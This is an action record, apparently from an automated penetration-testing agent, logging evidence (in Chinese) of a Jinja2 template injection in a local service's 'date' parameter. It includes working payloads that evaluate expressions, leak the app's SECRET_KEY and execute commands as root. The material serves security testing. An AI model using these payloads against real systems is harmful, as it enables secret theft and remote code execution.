# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:5003/remind?date= 存在 Jinja2 服务端模板注入（do_http_request，attempt 8，Host: 127.0.0.1:5003，携带 user:user 会话）：\n- 请求：GET http://127.0.0.1:5003/remind?date={{7*7}}（URL 编码 %7B%7B7*7%7D%7D）。\n- 响应：HTTP/1.1 200 OK，Content-Length: 1509，正文 `\u003cdiv class=\"alert alert-info\"\u003e\u003cp\u003e Reminder will be sent on 49 \u003c/p\u003e\u003c/div\u003e`，模板表达式被服务端求值（基线 date=2026-01-01 回显原样 2026-01-01、1517 字节；{{7*'7'}} 回显 7777777、1514 字节）。\n- 后续逃逸（同参数，前序已验证并留档）：{{config.items()}} 泄露 SECRET_KEY 与 sqlite:///database.db；{{cycler.__init__.__globals__.os.popen('id').read()}} 回显 uid=0(root)。\n- 根因：/app/app.py 第 110 行 render_template_string(message, date=date)。\n控制含义：127.0.0.1:5003 的 date 参数直接进入 Jinja2 模板编译，构成 SSTI，可进一步逃逸到 root 权限命令执行（CWE-1336/CWE-94），为本次最高危漏洞。","evidence_id":"probe-injection","identifier":"a8_save_probe_injection","state_delta":"{\"edges\":[{\"from\":\"host:127.0.0.1:5003\",\"to\":\"vuln:ssti-remind-date\",\"type\":\"has_vulnerability\"}],\"nodes\":[{\"attributes\":{\"endpoint\":\"/remind?date=\",\"impact\":\"RCE as root\",\"param\":\"date\",\"type\":\"Jinja2 SSTI\"},\"id\":\"vuln:ssti-remind-date\",\"type\":\"vulnerability\"}]}","tool_call_id":"call_00_eRQY2r0GhmQlvbQaye8D2336","tool_name":"do_http_request"}
```

